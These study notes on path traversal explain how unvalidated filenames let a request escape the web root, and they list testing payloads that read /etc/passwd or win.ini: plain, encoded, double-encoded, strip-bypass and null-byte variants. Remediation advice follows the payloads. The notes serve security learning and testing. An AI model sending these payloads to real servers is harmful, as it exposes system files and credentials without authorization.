# Path Traversal (Directory Traversal) - Study Notes

## Overview

Path traversal vulnerabilities allow an attacker to read arbitrary files on the server running an application. This can expose application source code, configuration files, credentials for back-end systems, and sensitive operating system files such as `/etc/passwd` on Linux or `C:\Windows\win.ini` on Windows.

## How It Works

When an application passes user-supplied input directly to a filesystem API without proper validation:

```http
GET /image?filename=218.png HTTP/1.1
```

The backend might construct a path such as `/var/www/images/` plus the supplied filename. Injection of `../` sequences can escape the web root:

```http
GET /image?filename=../../../etc/passwd HTTP/1.1
```

This resolves to `/var/www/images/../../../etc/passwd`, which is `/etc/passwd`.

## Common Testing Payloads

Basic Linux traversal:

```text
../../../etc/passwd
```

Basic Windows traversal:

```text
..\..\..\windows\win.ini
```

Absolute path:

```text
/etc/passwd
```

Non-recursive strip bypass:

```text
....//....//....//etc/passwd
```

URL-encoded traversal:

```text
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
```

Double URL-encoded traversal:

```text
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
```

Base folder validation bypass:

```text
/var/www/images/../../../etc/passwd
```

Legacy null byte extension bypass:

```text
../../../etc/passwd%00.png
```

## Remediation

- Avoid passing user-supplied input to filesystem APIs whenever possible. Prefer indirect index maps or database IDs.
- Validate input against an allowlist of permitted values.
- Canonicalize the resolved path with the platform filesystem API, such as `Path.normalize()` or `realpath()`.
- Verify that the canonical path starts with the expected base directory.
